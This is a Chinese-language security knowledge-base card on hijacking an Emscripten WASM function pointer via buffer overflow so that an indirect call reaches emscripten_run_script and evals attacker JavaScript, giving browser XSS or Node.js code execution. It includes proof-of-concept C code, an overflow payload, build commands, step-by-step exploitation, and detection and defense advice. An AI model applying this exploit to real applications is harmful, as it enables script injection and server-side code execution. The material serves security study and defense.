---
id: web-generic-xss-wasm-indirect-call-function-pointer-emscripten-run-script-eval
title: Emscripten WASM 间接函数调用劫持：函数指针覆写为 emscripten_run_script 的导入索引，签名匹配通过运行时校验 → eval 执行任意 JS（浏览器 XSS / Node.js 服务端代码执行）
type: scenario
domain: web
path: web/generic/xss
technique: wasm-indirect-call-function-pointer-emscripten-run-script-eval
tags:
- xss
- wasm
- webassembly
- emscripten
- function-pointer
- indirect-call
- memory-corruption
- eval
- nodejs
- rce
- client-side
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-19'
verification:
  verified_by: V1383
  verified_at: '2026-12-19T11:33:42+08:00'
  notes: 已对照原文 4.2/4.3 节核对：emscripten_run_script 的 eval 实现、Comms 结构 72 字节 payload、0x5 索引、emcc 命令、Node 输出 >>>Server side code execution! 均与原文一致；卡已注明索引随构建变化；dedup 判 new 核实无同链。
url: /docs/web/generic/xss/web-generic-xss-wasm-indirect-call-function-pointer-emscripten-run-script-eval/
draft: false
kb_aliases:
- emscripten_run_script XSS
- WASM 函数指针覆盖
- WASM 间接调用劫持
- wasm call_indirect 劫持
- emscripten 函数指针 eval
- Pointer_stringify eval XSS
- WASM 函数表索引覆写
- WASM 服务端代码执行
---

## 一句话结论

Emscripten 的 JS 互操作函数 `emscripten_run_script(ptr)` 的 JavaScript 实现是 `eval(Pointer_stringify(ptr))`。WASM 里 C 函数指针是函数表索引，间接调用只在运行时校验签名；若内存破坏（如 `memcpy` 溢出）把结构体中的函数指针 `Comms.out`（`void (*)(const char *)`）覆盖为 `emscripten_run_script` 的导入索引（原文示例 0x5），签名条件仍满足、运行时检查放行，`comms->out(comms->msg)` 就变成 `emscripten_run_script(comms->msg)` → `eval(攻击者字符串)`：浏览器中为 XSS，Node.js 里运行同一编译产物时则是服务端代码执行。

## 原理

- **WASM 函数指针 = 函数表下标**：C 的 `void (*out)(const char *)` 编译为线性内存里的 32 位表索引；`comms->out(arg)` 编译为 `call_indirect`（带类型签名检查）——运行时只比较被调函数的签名与调用点签名类型是否一致。
- **emscripten_run_script 的实现**：Emscripten 胶水代码中 `function _emscripten_run_script(ptr) { eval(Pointer_stringify(ptr)); }`，以 `env` 导入形式暴露给 wasm（占函数表一个槽位）。原文示例中 `&emscripten_run_script` 的值是 `0x5`（该次构建的导入索引，随导入顺序/编译选项而变）。
- **签名匹配即通过**：`extern void emscripten_run_script(const char *script);` 与 `Comms.out` 的 `void (*)(const char *)` 签名完全一致——把 out 覆写为 0x5 后，`call_indirect` 的类型检查仍成立，调用被放行，实际执行 `emscripten_run_script(comms->msg)` → `eval(comms->msg)`。
- **72 字节溢出 payload**：`typedef struct Comms { char msg[64]; uint16_t msg_len; void (*out)(const char *); } Comms;`
  - 开头放合法 JS：`alert('XSS');// `（`//` 让 eval 忽略后续填充字节，否则 eval 会因垃圾字节报错）；
  - 用空格填满 64 字节 msg，再填 2 字节对齐与 `\x40\x00`（msg_len）；
  - 最后 4 字节小端 `\x05\x00\x00\x00` 覆盖 `.out`。
  随后 `trigger(&comms)` 调用 `comms->out(comms->msg)` → `eval("alert('XSS');// ...")`。
- **为什么算一个利用原语**：这与传统二进制「覆写函数指针为 `system()`、参数为命令串」同构，只是目标换成 JS 互操作函数；用 `printf("%p", &emscripten_run_script)` 即可确认当前 build 的表索引。
- **Node.js 变体**：把同一 C 程序编译为 JS 模块（`emcc -o fn_ptr_code_exec.js fn_ptr_xss.c`）并用 `node` 运行；payload 换成 `console.log('>>>Server side code execution!');//`，eval 后打印出该行 → 服务端代码执行（原文称其影响大于浏览器 XSS）。
- **削弱可利用性的条件（原文）**：攻击者要控制函数指针值并可控制调用点的参数；目标函数签名要与 JS 互操作函数一致；目标互操作函数必须被 C/C++ 代码引用（否则被 LLVM 优化掉、不生成导入）；构建需未启用能拦住函数指针篡改的 Clang CFI；目标源码/编译配置里要真的用到（或配置带出）`emscripten_run_script` 这类函数。

## 触发条件

- 目标为 Emscripten 编译的 wasm 应用：浏览器页面，或在 Node.js 中运行其 JS 胶水产物（服务端）。
- 程序存在可被攻击者利用的内存破坏（`memcpy`/`strcpy` 溢出、越界写等），且能覆盖含函数指针的结构体字段。
- 该函数指针在 C/C++ 中被间接调用且调用时传入攻击者可控参数；目标互操作函数（如 `emscripten_run_script`）签名与调用点一致并保留在 wasm 导入/函数表里。
- 构建未启用（或未生效）能校验函数指针值的 CFI；目标 build 中存在 eval 型互操作函数的导入（通常要求代码主动使用或显式配置）。
- 浏览器场景为页面上下文 XSS；Node.js 场景为服务端代码执行。

## 利用步骤

1. 找函数指针与溢出点：C 源码/wasm 中结构体内的函数指针（如 `void (*out)(const char *)`），以及可覆盖它的内存破坏（原文用 72 字节 `memcpy(comms.msg, payload, 72)` 演示）。
2. 查 Emscripten 胶水：确认 `_emscripten_run_script` 实现为 `eval(Pointer_stringify(ptr))`，并用 `printf("%p", &emscripten_run_script)` 或调试取得它在本 build 的函数表索引（原文 0x5，示例里 `&communicate` 为 0x4）。
3. 构造 payload：`alert('XSS');// ` + 空格填充至 64 字节 + 对齐/msg_len 字节 + 4 字节小端索引 `\x05\x00\x00\x00`，写进 Comms 结构（覆盖 .out）。
4. 触发 `trigger(&comms)` → `call_indirect` 调到 emscripten_run_script → `eval(payload)` → 执行 JS。
5. 验证：`emcc -o fn_ptr_xss.html fn_ptr_xss.c` 后本地 Web 服务访问页面看 alert；Node 变体 `emcc -o fn_ptr_code_exec.js fn_ptr_xss.c` 后 `node fn_ptr_code_exec.js`。

## PoC

浏览器（XSS）示例（原文 C 代码，节选）：

```c
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <emscripten.h>

typedef struct Comms {
    char msg[64];
    uint16_t msg_len;
    void (*out)(const char *);
} Comms;

void trigger(Comms *comms) { comms->out(comms->msg); }
void communicate(const char *msg) { printf("%s", msg); }

int main(void) {
    Comms comms;
    comms.out = &communicate;
    printf("&communicate: %p\n", &communicate);
    printf("&emscripten_run_script: %p\n", &emscripten_run_script);  // 原文示例 0x5
    char *payload = "alert('XSS');// "   // 16 bytes; "//" lets eval work
                    "                "    // + 16
                    "                "    // + 16
                    "                "    // + 16 to fill .msg = 64
                    "  "                   // + 2 for alignment = 66
                    "\x40\x00"             // + 2 bytes to fill .msg_len = 68
                    "\x05\x00\x00\x00";    // + 4 bytes to overwrite .out = 72
    memcpy(comms.msg, payload, 72);
    emscripten_run_script("console.log('Porting my program to WASM!');");
    trigger(&comms);
    return 0;
}
```

Node.js（服务端代码执行）示例：同一程序只换 payload：

```c
char *payload = "console.log('>>>"    // 16
                "Server side code"    // + 16
                " execution!');//"    // + 16 ('//' lets eval work)
                "                "    // + 16 to fill .msg = 64
                "  "                  // + 2 for alignment = 66
                "\x40\x00"            // + 2 bytes to fill .msg_len = 68
                "\x05\x00\x00\x00";   // + 4 bytes to overwrite .out = 72
```

原文给出的 node 运行输出：

```text
&communicate: 0x4
&emscripten_run_script: 0x5
Porting my program to WASM! >>>Server side code execution!
```

说明：函数表索引（0x5）随构建/导入顺序变化，使用前需自行打印确认；本会话未编译执行。

## 变体与关联

- 同篇相邻手法：[[web-generic-xss-emscripten-linear-memory-buffer-overflow-static-string-innerhtml]]（wasm 线性内存溢出覆写相邻变量 → innerHTML DOM XSS）。
- 相关 wasm 内存原语：[[web-generic-wasm-unchecked-index-linear-memory-write]]（越界下标写相邻变量）、[[web-generic-wasm-exported-memory-secret-read]]（同源 JS 读线性内存常量）。
- 相近函数（同样能把字符串送进 JS 执行路径，可作为覆盖目标）：`emscripten_run_script_int`、`emscripten_run_script_string`、`emscripten_async_run_script(script, millis)`、`emscripten_async_load_script(script, onload, onerror)`。
- `EM_ASM` 宏（展开为 `emscripten_asm_const_int`，胶水里是 `ASM_CONSTS[code]()` 的函数数组）默认不经过 `eval`，通常不是直接命中；但若开发者在 EM_ASM 内部自行 `eval`/执行参数，则重新变成危险目标。
- 默认导入面里 `__syscall6/54/140/146`（close/ioctl/llseek/writev）等系统调用与 `enlargeMemory`、`abortOnCannotGrowMemory`、`_emscripten_memcpy_big` 等没有直接 JS 执行路径；`Module['print']` 默认写 `element.value`（不是 innerHTML）是安全的——开发者若改成 innerHTML 等危险 sink 才可利用。

## 检测与防御

- **检测**：审计 Emscripten 产物是否存在 `eval(Pointer_stringify(...))` 实现（`_emscripten_run_script`）及其导入；排查含函数指针、可被溢出的结构体字段与间接调用点；对 .wasm + 胶水 JS 做内存安全测试（ASan/SAFE_HEAP）。
- **防御**：避免使用 `emscripten_run_script` 及其 `_int`/`_string`/`async_*` 家族，改用 `EM_ASM` 宏并保证不 eval 参数；在 C/C++ 层修掉缓冲区溢出（长度校验、安全字符串函数）；按原文建议开启 Clang CFI（`-fsanitize=cfi`，原文写作 `-fsanitize = c`）并用优化移除未使用的导入；Node.js 服务端同样要对不可信输入做校验与隔离运行。
